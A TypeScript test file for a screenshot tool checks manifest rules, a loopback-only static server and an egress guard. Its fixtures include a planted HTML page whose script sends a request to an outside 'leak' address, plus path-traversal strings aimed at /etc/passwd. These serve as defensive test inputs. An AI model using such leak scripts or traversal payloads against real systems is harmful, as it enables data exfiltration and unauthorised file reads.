/** T-908 L3 pieces that need no Expo build: manifest rules, the static server, and the egress guard. */
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { isLoopbackUrl } from './capture.js';
import { Manifest, shotName } from './manifest.js';
import { resolveStatic, startStaticServer, type StaticServer } from './static-server.js';

const entry = { screen: 'home', route: '/', scenario: 'insights.basic', ready: 'home-title' };

describe('screen manifest', () => {
  it('names files screen.scenario.width.scheme.png', () => {
    expect(shotName(entry, 390, 'dark')).toBe('home.insights.basic.390.dark.png');
  });

  it('accepts a valid entry and refuses unknown keys, a bad route and a duplicate', () => {
    expect(Manifest.safeParse([entry]).success).toBe(true);
    expect(Manifest.safeParse([{ ...entry, extra: 1 }]).success).toBe(false);
    expect(Manifest.safeParse([{ ...entry, route: 'no-slash' }]).success).toBe(false);
    expect(Manifest.safeParse([entry, entry]).success).toBe(false);
    expect(Manifest.safeParse([]).success).toBe(false);
  });
});

describe('static server and loopback rule (L3)', () => {
  let dir: string;
  let site: StaticServer;

  beforeAll(async () => {
    dir = mkdtempSync(join(tmpdir(), 'screens-test-'));
    mkdirSync(join(dir, 'sub'));
    writeFileSync(join(dir, 'index.html'), '<p data-testid="ready">hi</p>');
    writeFileSync(
      join(dir, 'planted.html'),
      '<p data-testid="ready">hi</p><script>fetch("https://198.51.100.7/leak").catch(() => {})</script>',
    );
    site = await startStaticServer(dir);
  });
  afterAll(async () => {
    await site.close();
    rmSync(dir, { recursive: true, force: true });
  });

  it('binds to loopback and serves files, falling back to index.html for a route', async () => {
    expect(site.origin.startsWith('http://127.0.0.1:')).toBe(true);
    expect(await (await fetch(`${site.origin}/some/route`)).text()).toContain('hi');
    expect((await fetch(`${site.origin}/missing.js`)).status).toBe(404);
  });

  it('never maps a path outside the export directory to a file', () => {
    for (const p of ['/../etc/passwd', '/%2e%2e/%2e%2e/etc/passwd', '/..%2f..%2fetc/passwd']) {
      const found = resolveStatic(dir, p);
      // Normalised inside the root, so it is the page fallback or nothing, never /etc/passwd.
      expect(found === null || found === join(dir, 'index.html')).toBe(true);
    }
    expect(resolveStatic(dir, '/index.html')).toBe(join(dir, 'index.html'));
    expect(resolveStatic(dir, '/x.png')).toBeNull();
  });

  it('knows loopback URLs', () => {
    for (const u of [
      'http://127.0.0.1:1/',
      'http://localhost/',
      'http://[::1]:3/',
      'data:text/plain,x',
    ])
      expect(isLoopbackUrl(u)).toBe(true);
    for (const u of ['https://198.51.100.7/', 'https://example.invalid/', 'not a url'])
      expect(isLoopbackUrl(u)).toBe(false);
  });
});
